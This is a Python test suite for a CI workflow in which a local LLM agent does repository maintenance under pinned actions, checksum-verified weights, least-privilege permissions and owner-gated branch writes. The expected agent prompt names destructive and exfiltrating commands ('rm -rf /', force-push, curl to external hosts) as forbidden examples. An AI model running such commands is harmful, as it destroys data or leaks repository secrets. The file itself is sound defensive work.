"""Contract and unit tests for the local-only agentic maintenance standard."""

from __future__ import annotations

import hashlib
import json
import os
import platform
import re
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

import local_agent_maintenance as lam
import yaml

ROOT = Path(__file__).resolve().parents[1]
ACTION_PATH = ROOT / ".github/actions/setup-local-llm/action.yml"
WORKFLOW_PATH = ROOT / ".github/workflows/local-agent-maintenance.yml"
CONFIG_PATH = ROOT / "config/mini_swe_agent.yaml"
TEMPLATE_PATH = ROOT / "managed-files/templates/local-agent-maintenance.yml"
MANIFEST_PATH = ROOT / "managed-files/manifest.json"
STANDARD_DOC_PATH = ROOT / "docs/local-agentic-maintenance-standard.md"

EXPECTED_ACTION_SHAS = {
    "actions/checkout": "3d3c42e5aac5ba805825da76410c181273ba90b1",
    "actions/setup-python": "6d4fd22b20465ccc0f7354476588e8df7c9ca0e0",
    "actions/upload-artifact": "cf430e030ddbb5b0abf93d22962f4752f3646cd9",
    "actions/download-artifact": "9000827ccba6bdab643e8b6fd33ac0654aef8333",
    "actions/cache": "55cc8345863c7cc4c66a329aec7e433d2d1c52a9",
    "actions/github-script": "3a2844b7e9c422d3c10d287c895573f7108da1b3",
}

EXPECTED_SYSTEM_TEMPLATE = """\
You are an autonomous software maintenance agent running in a headless CI runner.
You have ONE tool: executing bash commands inside a `bash` code block.

STRICT EXECUTION RULES:
1. Output ONLY a single ```bash ... ``` block per turn. Do NOT write explanations, plans, or prose outside the code block.
2. You have a strict budget of {{ max_steps }} turns. Gather context quickly using targeted `rg`, `sed -n`, or `git diff` commands rather than dumping entire files.
3. Make minimal, surgical edits using Python one-liners or `apply_patch` / `git apply`—never rewrite whole files unless they are under 50 lines.
4. Never run destructive or network-exfiltrating commands (`rm -rf /`, `git push --force`, `curl` to external hosts).
5. Run the repository's validation command immediately after editing to verify your fix before finishing.
6. Once validation passes and `git status` shows only clean, intended changes, run `echo COMPLETE_TASK_AND_SUBMIT_FINAL_OUTPUT` as the sole command inside your final bash block.
"""

EXPECTED_INSTANCE_TEMPLATE = """\
Repository: {{ repo_name }}
Working Directory: {{ cwd }}

Task:
{{ task }}

Begin by inspecting the failing check or target files in a single bash command.
"""


class UniqueKeyLoader(yaml.SafeLoader):
    pass


def _construct_unique_mapping(
    loader: UniqueKeyLoader, node: yaml.nodes.MappingNode, deep: bool = False
) -> dict:
    mapping: dict = {}
    for key_node, value_node in node.value:
        key = loader.construct_object(key_node, deep=deep)
        if key in mapping:
            raise ValueError(f"Duplicate YAML key: {key!r}")
        mapping[key] = loader.construct_object(value_node, deep=deep)
    return mapping


UniqueKeyLoader.add_constructor(
    yaml.resolver.BaseResolver.DEFAULT_MAPPING_TAG,
    _construct_unique_mapping,
)


def _load_yaml(path: Path) -> dict:
    data = yaml.load(path.read_text(encoding="utf-8"), Loader=UniqueKeyLoader)
    assert isinstance(data, dict), f"Expected YAML mapping in {path}"
    return data


def _assert_no_run_template_injection(testcase: unittest.TestCase, steps: list[dict]) -> None:
    for idx, step in enumerate(steps):
        for program in (step.get("run", ""), step.get("with", {}).get("script", "")):
            testcase.assertNotIn(
                "${{",
                str(program),
                f"Template interpolation forbidden inside run block of step[{idx}] ({step.get('name')})",
            )


def _on_block(workflow: dict) -> dict:
    if "on" in workflow:
        return workflow["on"]
    if True in workflow:
        return workflow[True]
    raise AssertionError("Workflow missing 'on' block")


class SetupLocalLlmActionTests(unittest.TestCase):
    @unittest.skipUnless(platform.machine() in {"x86_64", "aarch64", "arm64"}
                         and shutil.which("jq") and shutil.which("bash"), "requires supported action runner tools")
    def test_plain_condition_is_explicit_and_rejects_wrong_model_before_acquisition(self) -> None:
        action = _load_yaml(ACTION_PATH)
        step = next(s for s in action["runs"]["steps"] if s.get("id") == "resolve")
        candidate = next(r for r in json.loads((ROOT / "profiles/merge-conflict-models.json").read_text())["candidates"]
                         if r["id"] == "qwen_coder_15b")
        artifact = candidate["artifact"]
        with tempfile.TemporaryDirectory() as td:
            output = Path(td, "output")
            env = dict(os.environ, GITHUB_ACTION_PATH=str(ACTION_PATH.parent), GITHUB_OUTPUT=str(output),
                RUNNER_TEMP_DIR=td, LLAMA_RELEASE="b11960", LLAMA_SHA256="",
                MODEL_REPO=artifact["model_id"], MODEL_FILE=artifact["filename"],
                MODEL_REV=artifact["revision"], MODEL_SHA256=artifact["sha256"],
                MODEL_ALIAS="qwen2.5-coder-1.5b-plain", RUNTIME_CONDITION="qwen-coder-15b-plain-v1")
            valid = subprocess.run(["bash", "-c", step["run"]], env=env, capture_output=True, check=False)
            self.assertEqual(valid.returncode, 0, valid.stderr.decode())
            for change in ({"RUNTIME_CONDITION": "unknown"}, {"RUNTIME_CONDITION": ""},
                           {"MODEL_SHA256": "0" * 64}, {"MODEL_ALIAS": "qwen3.5-9b-mtp"}):
                with self.subTest(change=change):
                    result = subprocess.run(["bash", "-c", step["run"]], env=env | change,
                                            capture_output=True, check=False)
                    self.assertNotEqual(result.returncode, 0)

    @unittest.skipUnless(shutil.which("bash"), "requires bash")
    def test_selected_server_argv_preserves_default_and_freezes_plain_decoder(self) -> None:
        action = _load_yaml(ACTION_PATH)
        step = next(s for s in action["runs"]["steps"] if s.get("id") == "start-server")
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            binary = root / "llama-bin/llama-server"
            binary.parent.mkdir()
            binary.write_text('#!/usr/bin/env bash\nprintf \'%s\\0\' "$@" > "$ARG_CAPTURE"\n')
            binary.chmod(0o700)
            for condition, context, decoder in (("accurate-mtp-v1", "16384", "draft-mtp"),
                                                ("qwen-coder-15b-plain-v1", "8192", "none")):
                with self.subTest(condition=condition):
                    env = dict(os.environ, CACHE_DIR=td, MODEL_PATH=str(root / "fixture.gguf"),
                        MODEL_ALIAS="fixture", LOG_FILE=str(root / "server.log"), PID_FILE=str(root / "pid"),
                        GITHUB_OUTPUT=str(root / "output"), ARG_CAPTURE=str(root / "argv"),
                        RUNTIME_CONDITION=condition)
                    subprocess.run(["bash", "-c", step["run"] + '\nwait "$SERVER_PID"\n'],
                                   env=env, check=True, capture_output=True)
                    argv = root.joinpath("argv").read_bytes().decode().split('\0')[:-1]
                    self.assertEqual(argv[argv.index("--ctx-size") + 1], context)
                    self.assertEqual(argv[argv.index("--spec-type") + 1], decoder)
                    self.assertEqual(argv.count("--spec-type"), 1)
                    self.assertEqual(argv[argv.index("--parallel") + 1], "1")
                    if condition == "accurate-mtp-v1":
                        self.assertIn("--spec-draft-n-max", argv)
                        self.assertNotIn("--n-predict", argv)
                    else:
                        self.assertNotIn("--spec-draft-n-max", argv)
                        self.assertNotIn("--spec-draft-p-min", argv)
                        self.assertEqual(argv[argv.index("--n-predict") + 1], "2048")
                        self.assertIn("--no-context-shift", argv)

    @unittest.skipUnless(platform.machine() in {"x86_64", "aarch64", "arm64"}
                         and shutil.which("jq") and shutil.which("bash"), "requires supported action runner tools")
    def test_resolve_pinned_weights_without_network_or_cache_writes(self) -> None:
        action = _load_yaml(ACTION_PATH)
        step = next(s for s in action["runs"]["steps"] if s.get("id") == "resolve")
        models = json.loads(MANIFEST_PATH.read_text())["local_agentic_maintenance"]["tiers"]
        with tempfile.TemporaryDirectory() as td:
            output = Path(td, "output")
            env = dict(os.environ, GITHUB_ACTION_PATH=str(ACTION_PATH.parent), GITHUB_OUTPUT=str(output),
                       RUNNER_TEMP_DIR=td, LLAMA_RELEASE="b11960", LLAMA_SHA256="", MODEL_SHA256="", MODEL_REV="")
            for name, model in models.items():
                spec = lam.MODEL_TIERS[name]
                env.update(MODEL_ALIAS=spec.model_alias, MODEL_REPO=spec.model_repo, MODEL_FILE=spec.model_file)
                output.write_text("")
                subprocess.run(["bash", "-c", step["run"]], env=env, check=True)
                pins = dict(line.split("=", 1) for line in output.read_text().splitlines())
                self.assertEqual(pins["model_revision"], model["model_revision"])
                self.assertEqual(pins["model_sha256"], model["model_sha256"])
            for override in ({"MODEL_REV": "main"}, {"MODEL_REV": "1" * 40}, {"MODEL_FILE": "unknown.gguf"}):
                result = subprocess.run(["bash", "-c", step["run"]], env=env | override, check=False, capture_output=True)
                self.assertNotEqual(result.returncode, 0)

    def test_defaults_pins_cache_and_mtp_launch_flags(self) -> None:
        raw = ACTION_PATH.read_text(encoding="utf-8")
        action = _load_yaml(ACTION_PATH)

        inputs = action["inputs"]
        self.assertEqual(inputs["model_repo"]["default"], "unsloth/Qwen3.5-9B-MTP-GGUF")
        self.assertEqual(inputs["model_file"]["default"], "Qwen3.5-9B-Q4_K_M.gguf")
        self.assertEqual(inputs["model_alias"]["default"], "qwen3.5-9b-mtp")
        self.assertEqual(inputs["llama_cpp_release"]["default"], "b11960")

        steps = action["runs"]["steps"]
        _assert_no_run_template_injection(self, steps)

        cache_step = next(s for s in steps if s.get("id") == "cache-llm")
        self.assertEqual(
            cache_step["uses"],
            f"actions/cache/restore@{EXPECTED_ACTION_SHAS['actions/cache']}",
        )
        self.assertTrue(
            cache_step["with"]["key"].startswith("${{ runner.os }}-${{ inputs.model_file }}")
        )
        self.assertIn("steps.resolve.outputs.cache_fingerprint", cache_step["with"]["key"])
        resolve_step = next(s for s in steps if s.get("id") == "resolve")
        self.assertIn("CACHE_FINGERPRINT=", resolve_step["run"])
        self.assertIn("cache_fingerprint=", resolve_step["run"])

        download_step = next(
            s for s in steps if "8000000000" in str(s.get("run", ""))
        )
        self.assertIn("31cc3a6bc638ac6c48dc4b1b74888f1eaadf3d14227c1e5f67daf9a49541d97a", raw)
        self.assertIn("0065ecfbffe8a790bb0d28059a3320cdc8f723b7f3f248cdc8bfc04790927715", raw)
        self.assertNotIn("FALLBACK_URL", download_step["run"])
        self.assertIn('sha256sum --check --status', download_step["run"])
        self.assertNotIn("actions/cache@", raw)
        self.assertNotIn("actions/cache/save@", raw)
        self.assertIn("47475546", download_step["run"])

        start_step = next(s for s in steps if s.get("id") == "start-server")
        self.assertEqual(start_step["env"]["LLAMA_ARG_LOG_VERBOSITY"], "4")
        start_run = start_step["run"]
        for required_flag in (
            '--model "$MODEL_PATH"',
            '--alias "$MODEL_ALIAS"',
            "--host 127.0.0.1",
            "--port 8080",
            "--ctx-size 16384",
            "--threads 4",
            "--threads-batch 4",
            "--batch-size 1024",
            "--ubatch-size 256",
            "--parallel 1",
            "--jinja",
            "--spec-type draft-mtp",
            "--spec-draft-n-max 3",
            "--spec-draft-p-min 0.65",
            "--cache-type-k q8_0",
            "--cache-type-v q8_0",
            "--temp 0.6",
            "--top-p 0.95",
            "--top-k 20",
            "--min-p 0.00",
            """--chat-template-kwargs '{"enable_thinking":false}'""",
        ):
            self.assertIn(required_flag, start_run)

        verify_step = next(
            s for s in steps if s.get("name") == "Verify llama-server health and MTP initialization"
        )
        verify_run = verify_step["run"]
        self.assertIn("http://127.0.0.1:8080/health", verify_run)
        self.assertIn('(draft-mtp|speculative.*mtp|n_draft.*=.*3)', verify_run)
        self.assertIn("http://127.0.0.1:8080/v1/chat/completions", verify_run)
        self.assertIn("Verified: llama-server active with draft-mtp enabled.", verify_run)
        self.assertNotIn("http://127.0.0 ", raw)
        self.assertNotIn("http://127.0.0/", raw)
        self.assertNotIn("http://127.0.0\n", raw)


class LocalAgentMaintenanceWorkflowTests(unittest.TestCase):
    @unittest.skipUnless(
        shutil.which("git") and shutil.which("bash"), "requires action runner tools"
    )
    def test_receiver_precheck_sees_only_its_own_checkout(self) -> None:
        steps = _load_yaml(WORKFLOW_PATH)["jobs"]["agent-maintenance"]["steps"]
        checkouts = [
            s["with"]
            for s in steps
            if s.get("uses", "").startswith("actions/checkout@")
        ]
        precheck = next(s for s in steps if s.get("id") == "precheck")
        with tempfile.TemporaryDirectory() as td:
            workspace = Path(td) / "workspace"
            for spec in checkouts:
                subprocess.run(
                    ["git", "init", "-q", workspace / spec.get("path", ".")], check=True
                )
            receiver = workspace / checkouts[0].get("path", ".")
            subprocess.run(
                [
                    "git",
                    "-c",
                    "user.name=Test",
                    "-c",
                    "user.email=test@example.org",
                    "commit",
                    "-q",
                    "--allow-empty",
                    "-m",
                    "fixture",
                ],
                cwd=receiver,
                check=True,
            )
            output = Path(td) / "outputs"
            # Standalone receivers reject nested repositories even when git status ignores them.
            env = dict(
                os.environ,
                GITHUB_OUTPUT=str(output),
                RUNNER_TEMP_DIR=td,
                REPO_NAME="fixture/standalone",
                TASK_TYPE="docs",
                TASK_PROMPT="",
                PRECHECK_COMMAND='test -z "$(find . -mindepth 2 -name .git -print -quit)"',
            )
            subprocess.run(
                ["bash", "-c", precheck["run"]],
                check=True,
                env=env,
                cwd=workspace / precheck.get("working-directory", "."),
            )
            self.assertIn("needs_agent=false", output.read_text())
            for step in steps:
                if any(
                    key in step.get("run", "")
                    for key in ("git rev-parse HEAD", "--cwd", "--repo-dir")
                ):
                    self.assertEqual(
                        workspace / step.get("working-directory", "."), receiver
                    )

    @unittest.skipUnless(shutil.which("node"), "requires the JavaScript action runtime")
    def test_activity_paginated_observation_is_complete_or_unavailable(self) -> None:
        harness = """
        const assert = require('node:assert/strict');
        const fixture = JSON.parse(require('node:fs').readFileSync(0, 'utf8'));
        const observe = require(process.argv[1]);
        const outputs = {}, errors = [], calls = [];
        const list = () => { throw new Error('pagination must own list requests'); };
        const github = {
          rest: {repos: {get: async p => {
            calls.push(['metadata', p]);
            if (fixture.fail === 'metadata') throw new Error('private fixture request');
            return {data: fixture.metadata};
          }}, pulls: {list}},
          paginate: async (method, p) => {
            assert.equal(method, list);
            calls.push(['paginate', p]);
            const result = [];
            for (const page of fixture.pages) {
              if (page === null) throw new Error('private fixture request');
              result.push(...page);
            }
            return fixture.malformed ? {} : result;
          },
        };
        observe({github, context: {repo: {owner: 'fixture', repo: 'example'}},
          core: {setOutput: (k, v) => { outputs[k] = v; }, setFailed: m => errors.push(m)}})
          .then(() => process.stdout.write(JSON.stringify({outputs, errors, calls})));
        """
        candidate = {"head": {"ref": "agent/maintenance-docs-1"}, "html_url": "https://example.invalid/1"}
        normal = {"head": {"ref": "feature"}, "html_url": "https://example.invalid/2"}
        fixture = {"metadata": {"archived": False, "pushed_at": None}, "pages": [[normal], [candidate]]}
        cases = [({}, True, True), ({"pages": [[], []]}, True, False),
                 ({"pages": [[candidate], [dict(candidate, html_url="https://example.invalid/later")]]}, True, True),
                 ({"fail": "metadata"}, False, False), ({"pages": [[normal], None]}, False, False),
                 ({"metadata": {"archived": "false", "pushed_at": None}}, False, False),
                 ({"metadata": {"archived": False}}, False, False),
                 ({"pages": [[{"head": {"ref": "feature"}}]]}, False, False),
                 ({"malformed": True}, False, False)]
        for changes, valid, found in cases:
            with self.subTest(changes=changes):
                result = subprocess.run(
                    ["node", "-e", harness, str(ROOT / "scripts/maintenance_activity.cjs")],
                    input=json.dumps(fixture | changes), text=True, capture_output=True, check=True,
                    timeout=20,
                )
                observed = json.loads(result.stdout)
                for kind, parameters in observed["calls"]:
                    self.assertEqual(parameters["request"], {"timeout": 15000})
                    self.assertEqual((parameters["owner"], parameters["repo"]), ("fixture", "example"))
                    if kind == "paginate":
                        self.assertEqual((parameters["state"], parameters["per_page"]), ("open", 100))
                if valid:
                    self.assertEqual(observed["errors"], [])
                    self.assertEqual(observed["outputs"], {
                        "repo_archived": "false", "last_pushed_at": "",
                        "has_open_maintenance_pr": str(found).lower(),
                        "open_maintenance_pr_url": candidate["html_url"] if found else "",
                        "open_maintenance_branch": candidate["head"]["ref"] if found else "",
                    })
                else:
                    self.assertEqual(observed["outputs"], {})
                    self.assertEqual(observed["errors"], ["Repository activity is unavailable or invalid."])
                    self.assertNotIn("private fixture request", result.stdout + result.stderr)

    @unittest.skipUnless(shutil.which("jq") and shutil.which("bash"), "requires action runner tools")
    def test_candidate_only_on_new_ref_and_unchanged_public_default(self) -> None:
        writer = _load_yaml(WORKFLOW_PATH)["jobs"]["write-branch"]["steps"][-1]["run"]
        # Only live GitHub metadata is simulated. The patch, Git refs and push are real and local.
        runner = 'gh() { printf "%s" "$REPO_JSON"; }\n' + writer
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            remote = root / "origin.git"
            work = root / "work"

            def git(cwd: Path, *args: str) -> str:
                return subprocess.check_output(["git", *args], cwd=cwd, text=True, stderr=subprocess.PIPE).strip()

            git(root, "init", "--bare", "-b", "main", str(remote))
            git(root, "clone", str(remote), str(work))
            doc = work / "README.md"
            doc.write_text("Old\n")
            git(work, "add", ".")
            git(work, "-c", "user.name=Test", "-c", "user.email=test@example.invalid", "commit", "-m", "base")
            git(work, "push", "origin", "main")
            base = git(work, "rev-parse", "HEAD")
            doc.write_text("New\n")
            patch = root / "candidate.patch"
            self.assertTrue(lam.validate_candidate_diff(work, patch_out=patch)["valid"])
            git(work, "restore", "README.md")
            branch = "agent/maintenance-docs-1"
            metadata = {"id": 42, "full_name": "edithatogo/example", "owner": {"id": 15080672}, "visibility": "public",
                            "private": False, "fork": False, "archived": False, "disabled": False, "has_pull_requests": True,
                            "default_branch": "main"}
            env = dict(os.environ, GH_TOKEN="fixture", BRANCH_NAME=branch, DEFAULT_BRANCH="main",
                       GITHUB_REPOSITORY_ID="42", GITHUB_REPOSITORY="edithatogo/example",
                       REPO_JSON=json.dumps(metadata), GITHUB_STEP_SUMMARY=str(root / "summary"),
                       TASK_TYPE="docs", MODEL_ALIAS="fixture", CANDIDATE_DIR=td, EXPECTED_BASE_SHA=base,
                       EXPECTED_PATCH_SHA256=hashlib.sha256(patch.read_bytes()).hexdigest())

            def publish(ok: bool, **changes: str) -> None:
                with tempfile.TemporaryDirectory(dir=root) as checkout:
                    git(root, "clone", str(remote), checkout)
                    git(Path(checkout), "checkout", "--detach", base)
                    before = git(remote, "show-ref")
                    result = subprocess.run(["bash", "-c", runner], cwd=checkout, env=env | changes,
                                            text=True, check=False, capture_output=True)
                    self.assertEqual(result.returncode == 0, ok, result.stdout + result.stderr)
                    if not ok:
                        self.assertEqual(git(remote, "show-ref"), before)

            publish(False, EXPECTED_PATCH_SHA256="0" * 64)
            publish(False, BRANCH_NAME="main")
            publish(False, GITHUB_REPOSITORY_ID="43")
            for change in ({"private": True}, {"visibility": "internal"}, {"fork": True}, {"disabled": True},
                           {"archived": True}, {"owner": {"id": 1}}, {"default_branch": "trunk"}):
                publish(False, REPO_JSON=json.dumps(metadata | change))
            publish(True)
            self.assertEqual(git(remote, "show", f"{branch}:README.md"), "New")
            self.assertEqual(git(remote, "rev-parse", "main"), base)
            publish(False)
            git(remote, "update-ref", "refs/heads/main", git(remote, "rev-parse", branch))
            publish(False, BRANCH_NAME="agent/maintenance-docs-2")

    def test_permissions_triggers_concurrency_and_pins(self) -> None:
        raw = WORKFLOW_PATH.read_text(encoding="utf-8")
        workflow = _load_yaml(WORKFLOW_PATH)
        on_block = _on_block(workflow)

        for trigger in ("workflow_call", "schedule", "pull_request", "issue_comment", "workflow_dispatch"):
            self.assertIn(trigger, on_block)

        self.assertEqual(on_block["schedule"], [{"cron": "43 0,12 * * *"}])
        self.assertEqual(workflow["permissions"], {})
        template = _load_yaml(TEMPLATE_PATH)
        self.assertNotEqual(
            workflow["concurrency"]["group"],
            template["concurrency"]["group"],
        )
        for event in ("workflow_call", "workflow_dispatch"):
            self.assertIs(on_block[event]["inputs"]["dry_run"]["default"], True)
            self.assertIs(on_block[event]["inputs"]["allow_write_branch"]["default"], event == "workflow_dispatch")
            self.assertIs(on_block[event]["inputs"]["allow_write_pr"]["default"], False)
        self.assertIs(on_block["workflow_dispatch"]["inputs"]["verify_pr_writer_app"]["default"], False)
        self.assertIs(on_block["workflow_call"]["secrets"]["LOCAL_AGENT_PR_APP_PRIVATE_KEY"]["required"], False)
        self.assertEqual(
            workflow["concurrency"]["cancel-in-progress"],
            "${{ github.event_name == 'pull_request' }}",
        )
        self.assertNotIn("pull_request_target", raw)
        self.assertNotIn("step-security/harden-runner", raw)
        self.assertNotIn("http://127.0.0/", raw)

        jobs = workflow["jobs"]
        self.assertEqual(
            jobs["route-model-tier"]["permissions"],
            {"contents": "read", "issues": "read", "pull-requests": "read"},
        )
        self.assertEqual(jobs["agent-maintenance"]["timeout-minutes"], 20)
        self.assertEqual(jobs["agent-maintenance"]["permissions"], {"contents": "read"})
        self.assertIn("github.event.repository.visibility == 'public'", jobs["route-model-tier"]["if"])
        self.assertIn("github.event.repository.fork == false", jobs["route-model-tier"]["if"])
        self.assertEqual(jobs["write-branch"]["permissions"], {"contents": "write"})
        self.assertEqual(jobs["create-pr"]["permissions"], {"contents": "read"})
        self.assertEqual(jobs["verify-pr-writer-app"]["permissions"], {})
        self.assertIn("inputs.verify_pr_writer_app != true", jobs["route-model-tier"]["if"])
        self.assertIn("inputs.verify_pr_writer_app == true", jobs["verify-pr-writer-app"]["if"])
        self.assertIn("check-config", jobs["verify-pr-writer-app"]["steps"][-1]["run"])
        for name, job in jobs.items():
            with self.subTest(app_access=name):
                self.assertEqual("LOCAL_AGENT_PR_APP_PRIVATE_KEY" in str(job),
                                 name in ("verify-pr-writer-app", "create-pr"))
        self.assertIn("!inputs.allow_write_pr", jobs["write-branch"]["if"])
        self.assertIn("!inputs.allow_write_branch", jobs["create-pr"]["if"])
        self.assertIn("github.event.inputs.allow_write_pr == 'true'", jobs["create-pr"]["if"])
        self.assertIn("inputs.allow_write_pr == true", jobs["create-pr"]["if"])
        self.assertNotIn("gh pr create", raw)
        self.assertNotIn("gh issue comment", raw)
        self.assertIn("!inputs.validate_command && !inputs.precheck_command", raw)
        self.assertIn("--require-hashes -r ../.standards-tooling/tooling/local-agent/requirements.txt", raw)
        self.assertIn("inputs.validate_command || inputs.precheck_command", raw)
        for part in ("github.event_name == 'workflow_dispatch'", "github.repository_owner_id == '15080672'",
                     "github.actor_id == github.repository_owner_id", "github.triggering_actor == github.repository_owner",
                     "github.ref == format('refs/heads/{0}', github.event.repository.default_branch)",
                     "inputs.dry_run == false", "inputs.allow_write_branch == true",
                     "needs.agent-maintenance.outputs.patch_ready == 'true'"):
            self.assertIn(part, jobs["write-branch"]["if"])
            if part != "inputs.allow_write_branch == true":
                self.assertIn(part, jobs["create-pr"]["if"])

        for output_name in ("model_tier", "model_repo", "model_file", "max_steps"):
            self.assertIn(output_name, jobs["route-model-tier"]["outputs"])

        for job_id, job in jobs.items():
            with self.subTest(job=job_id):
                steps = job["steps"]
                _assert_no_run_template_injection(self, steps)
                for step in steps:
                    uses = step.get("uses", "")
                    if not uses or uses.startswith("./"):
                        continue
                    self.assertRegex(uses, r"^[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+@[0-9a-f]{40}$")
                    action, sha = uses.split("@", 1)
                    self.assertEqual(sha, EXPECTED_ACTION_SHAS[action])
                    if action == "actions/checkout":
                        self.assertIs(step["with"]["persist-credentials"], False)
                        if step["with"].get("repository") == "edithatogo/repository-standards":
                            self.assertEqual(step["with"].get("ref"), "${{ job.workflow_sha }}")
                            self.assertNotIn("inputs.standards_ref", str(step["with"].get("ref", "")))
                        elif step["with"].get("repository") == "edithatogo/models_lang":
                            self.assertEqual(
                                step["with"].get("ref"),
                                "195c374eb6cdc585dcfae538a4bd41f3bc308fe8",
                            )
                        elif job_id in {"agent-maintenance", "write-branch", "create-pr"}:
                            if job_id != "write-branch":
                                self.assertEqual(step["with"]["path"], "target-repo")
                            self.assertNotIn(
                                "ref",
                                step["with"],
                                f"Target checkout in {job_id} must omit dynamic ref",
                            )
                            self.assertEqual(step["with"].get("fetch-depth", 1), 2 if job_id == "agent-maintenance" else 1)

        # Every job loading central tooling checks its authoritative workflow identity.
        for verified_job in ("route-model-tier", "agent-maintenance", "verify-pr-writer-app", "create-pr"):
            id_step = next(
                s
                for s in jobs[verified_job]["steps"]
                if s.get("name") == "Verify authoritative workflow identity"
            )
            self.assertIn("STANDARDS_REF", id_step["env"])
            self.assertIn("WORKFLOW_SHA", id_step["env"])
            self.assertEqual(id_step["env"]["WORKFLOW_SHA"], "${{ job.workflow_sha }}")
            self.assertIn('"$STANDARDS_REF" == "$WORKFLOW_SHA"', id_step["run"])

        # Ensure activity inspection runs for all triggers (not only schedule).
        activity_step = next(
            s for s in jobs["route-model-tier"]["steps"] if s.get("id") == "activity"
        )
        self.assertNotIn("if", activity_step)
        self.assertEqual(activity_step["uses"], "actions/github-script@" + EXPECTED_ACTION_SHAS["actions/github-script"])
        self.assertEqual(activity_step["with"]["retries"], 2)
        self.assertIs(activity_step["with"]["debug"], False)
        self.assertEqual(activity_step["with"]["retry-exempt-status-codes"], "400,401,403,404,422")
        self.assertEqual(activity_step["with"]["script"].strip(),
                         "await require('./.standards-tooling/scripts/maintenance_activity.cjs')({github, context, core});")
        self.assertNotIn("run", activity_step)

        # Ensure route-model-tier gates passive triggers via ROUTE_AUTO_ENABLED.
        route_step = next(s for s in jobs["route-model-tier"]["steps"] if s.get("id") == "route")
        self.assertIn("ROUTE_AUTO_ENABLED", route_step["env"])
        self.assertIn("LOCAL_AGENT_MAINTENANCE_ENABLED", route_step["env"]["ROUTE_AUTO_ENABLED"])
        self.assertIn("ROUTE_OPEN_MAINTENANCE_PR_URL", route_step["env"])
        self.assertIn("ROUTE_OPEN_MAINTENANCE_BRANCH", route_step["env"])
        self.assertIn("ROUTE_DRY_RUN", route_step["env"])

        # Ensure agent-maintenance provisions Python 3.15.1 validation tooling, skips LLM startup
        # when precheck passes, aligns pull_request checkouts to HEAD^2, stops server, preserves
        # diagnostics on failure, uses isolated venv Python for check-diff, and discards bad diffs.
        agent_env = jobs["agent-maintenance"].get("env", {})
        self.assertEqual(agent_env.get("PYTHONDONTWRITEBYTECODE"), "1")
        maint_steps = jobs["agent-maintenance"]["steps"]
        align_step = next(
            s for s in maint_steps if s.get("name") == "Align pull_request checkout to source PR head"
        )
        self.assertIn("HEAD^2", align_step["run"])
        self.assertIn("git checkout --detach", align_step["run"])
        provision_step = next(
            s
            for s in maint_steps
            if s.get("name") == "Provision repository-standards Python 3.15.1 validation venv"
        )
        self.assertIn("--require-hashes", provision_step["run"])
        self.assertIn("install_verified_local_package.py", provision_step["run"])
        self.assertIn("standards-validate-venv", provision_step["run"])
        precheck_step = next(s for s in maint_steps if s.get("id") == "precheck")
        self.assertIn("scripts/run_policy_gate.py --full --workers 4", precheck_step["run"])
        self.assertIn("standards-validate-venv/bin/python", precheck_step["run"])
        setup_step = next(s for s in maint_steps if s.get("id") == "local-llm")
        self.assertEqual(setup_step["if"], "steps.precheck.outputs.needs_agent == 'true'")
        self.assertEqual(setup_step["uses"], "./.standards-tooling/.github/actions/setup-local-llm")
        stop_step = next(s for s in maint_steps if s.get("name") == "Stop local llama-server process")
        self.assertEqual(stop_step["if"], "always()")
        validate_step = next(s for s in maint_steps if s.get("id") == "validate")
        self.assertIn("scripts/run_policy_gate.py --full --workers 4", validate_step["run"])
        self.assertIn("standards-validate-venv/bin/python", validate_step["run"])
        self.assertIn("mswea-venv/bin/python", validate_step["run"])
        self.assertIn("git checkout -- .", validate_step["run"])
        self.assertIn("git clean -fd", validate_step["run"])
        self.assertIn("post-validate.log", validate_step["run"])

        stage_diag_step = next(
            s for s in maint_steps if s.get("name") == "Stage failure-safe diagnostic artifacts"
        )
        self.assertEqual(stage_diag_step["if"], "always() && steps.precheck.outputs.base_sha != ''")
        self.assertNotIn("candidate.patch", stage_diag_step["run"])
        for expected_diag in ("precheck.log", "post-validate.log", "llama-server.log", "agent-receipt.json", "diff-check.json"):
            self.assertIn(expected_diag, stage_diag_step["run"])
        upload_diag_step = next(
            s for s in maint_steps if s.get("name") == "Upload maintenance diagnostic artifacts"
        )
        self.assertEqual(upload_diag_step["if"], "always() && steps.precheck.outputs.base_sha != ''")
        self.assertEqual(
            upload_diag_step["uses"],
            f"actions/upload-artifact@{EXPECTED_ACTION_SHAS['actions/upload-artifact']}",
        )
        self.assertEqual(upload_diag_step["with"]["if-no-files-found"], "ignore")

        # Only a default-branch dispatch can publish the exact same-run patch.
        pr_steps = jobs["write-branch"]["steps"]
        download_step = next(
            s for s in pr_steps if str(s.get("uses", "")).startswith("actions/download-artifact@")
        )
        self.assertEqual(
            download_step["with"]["artifact-ids"],
            "${{ needs.agent-maintenance.outputs.candidate_artifact_id || '0' }}",
        )
        self.assertEqual(download_step["with"]["digest-mismatch"], "error")
        create_step = next(
            s for s in pr_steps if "push origin" in str(s.get("run", ""))
        )
        self.assertEqual(
            create_step["env"]["EXPECTED_BASE_SHA"],
            "${{ needs.agent-maintenance.outputs.base_sha }}",
        )
        self.assertIn("git rev-parse HEAD", create_step["run"])
        self.assertIn('"$ACTUAL_BASE_SHA" == "$EXPECTED_BASE_SHA"', create_step["run"])
        self.assertIn("ls-remote --refs", create_step["run"])
        self.assertIn("EXPECTED_PATCH_SHA256", create_step["run"])
        self.assertIn("agent/maintenance-", create_step["run"])
        self.assertNotIn("--force", create_step["run"])
        app_steps = jobs["create-pr"]["steps"]
        app_download = next(s for s in app_steps if s.get("uses", "").startswith("actions/download-artifact@"))
        self.assertEqual(app_download["with"], download_step["with"])
        app = app_steps[-1]
        self.assertEqual(app["working-directory"], "target-repo")
        self.assertIn("local_agent_pr_credential.py", app["run"])
        for flag in ("--expected-remote-ref", "--expected-base-sha", "--expected-patch-sha256"):
            self.assertIn(flag, app["run"])
        self.assertNotIn("git push", app["run"])


class MiniSweAgentConfigTests(unittest.TestCase):
    def test_exact_prompts_and_cpu_guardrails(self) -> None:
        cfg = _load_yaml(CONFIG_PATH)
        self.assertEqual(cfg["agent"]["system_template"], EXPECTED_SYSTEM_TEMPLATE)
        self.assertEqual(cfg["agent"]["instance_template"], EXPECTED_INSTANCE_TEMPLATE)
        self.assertEqual(cfg["agent"]["step_limit"], 6)

        model = cfg["model"]
        self.assertEqual(model["model_class"], "litellm_textbased")
        self.assertEqual(model["action_regex"], r"```bash\s*\n(.*?)\n```")
